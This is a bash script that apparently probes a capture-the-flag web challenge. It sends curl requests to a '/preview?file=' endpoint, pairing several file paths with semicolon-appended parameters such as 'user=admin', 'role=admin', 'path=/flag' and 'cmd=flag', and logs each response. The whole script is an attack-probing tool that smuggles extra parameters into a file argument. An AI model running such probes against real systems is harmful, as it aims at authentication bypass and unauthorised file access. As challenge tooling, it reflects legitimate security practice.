#!/usr/bin/env bash
set -euo pipefail

base="${1:-http://chal3.teagod.tech:34116}"
out_dir="$(cd "$(dirname "$0")" && pwd)/auth_interface"
mkdir -p "$out_dir"

suffixes=(
  "name=auth;handler=component;user=admin"
  "name=auth;handler=component;username=admin"
  "name=auth;handler=component;role=admin"
  "name=auth;handler=component;admin=true"
  "name=auth;handler=component;token=admin"
  "name=auth;handler=component;password=admin"
  "name=auth;handler=component;username=admin;password=admin"
  "name=auth;handler=component;user=admin;pass=admin"
  "name=auth;handler=component;action=login"
  "name=auth;handler=component;action=flag"
  "name=auth;handler=component;op=login"
  "name=auth;handler=component;op=flag"
  "name=auth;handler=component;method=login"
  "name=auth;handler=component;method=flag"
  "name=auth;handler=component;cmd=flag"
  "name=auth;handler=component;debug=1"
  "name=auth;handler=component;verbose=1"
  "name=auth;handler=component;check=1"
  "name=auth;handler=component;nonce=codexprobe"
  "name=auth;handler=component;path=/flag"
  "name=auth;handler=component;file=/flag"
  "name=auth;handler=component;target=/flag"
  "name=auth;handler=component;next=/flag"
)

prefix_files=(
  "/assets/manual.css"
  "/login"
  "/api/info"
  "/flag"
  "/"
)

{
  printf 'base=%s\n' "$base"
  i=0
  for file in "${prefix_files[@]}"; do
    for suffix in "${suffixes[@]}"; do
      i=$((i + 1))
      req="/preview?file=${file};${suffix}"
      body="$out_dir/$(printf '%03d' "$i").body"
      headers="$out_dir/$(printf '%03d' "$i").headers"
      code="$(curl -sS -m 10 -D "$headers" -o "$body" -w '%{http_code}' "$base$req" || true)"
      bytes="$(wc -c < "$body" | tr -d ' ')"
      printf '%-115s code=%s bytes=%s' "$req" "$code" "$bytes"
      if [[ "$bytes" -gt 0 && "$bytes" -le 900 ]]; then
        printf ' body='
        tr '\n' ' ' < "$body" | head -c 520
      fi
      printf '\n'
    done
  done
} | tee "$out_dir/summary.txt"
